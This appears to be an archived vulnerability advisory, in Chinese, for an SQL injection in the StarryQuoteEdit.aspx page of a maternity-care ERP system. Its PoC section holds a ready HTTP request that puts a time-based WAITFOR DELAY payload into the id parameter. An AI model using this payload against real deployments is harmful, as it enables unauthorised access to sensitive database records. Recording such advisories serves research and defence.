---
title: 月子会所ERPStarryQuoteEdit.aspx存在sql注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 月子会所ERP
published: '2024-04-07'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6645.html
biupoc_url: https://poc.biu.life/ti/NRbJHl77uyLuC9IK6mkxRcxdcsYoj07KSN_rl1VtoyzDVsrVVpzMR15-w9kC0MMa2khLdanoKX7dCIP4Net15j2H1zkC3Edd7Qx18kk
references:
- https://www.ddpoc.com/DVB-2024-6645.html
---

# 月子会所ERPStarryQuoteEdit.aspx存在sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NRbJHl77uyLuC9IK6mkxRcxdcsYoj07KSN_rl1VtoyzDVsrVVpzMR15-w9kC0MMa2khLdanoKX7dCIP4Net15j2H1zkC3Edd7Qx18kk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：月子会所ERP
- **收录日期**：2024-04-07
- **PoC 状态**：Public

## 描述

武汉金同方科技有限公司是一家为母婴服务行业提供信息化解决方案的公司。武汉金同方科技有限公司月子护理ERP管理平台StarryQuoteEdit.aspx存在SQL注入漏洞，攻击者可利用该漏洞获取数据库敏感信息。

## PoC

```http
GET /Page/SalerManager/StarryQuoteEdit.aspx?id=1;WAITFOR%20DELAY%20%270:0:0%27--+ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2024/2024_月子会所erpstarryquoteedit-aspx存在sql注入.http`](../../pocs/2024/2024_月子会所erpstarryquoteedit-aspx存在sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6645.html
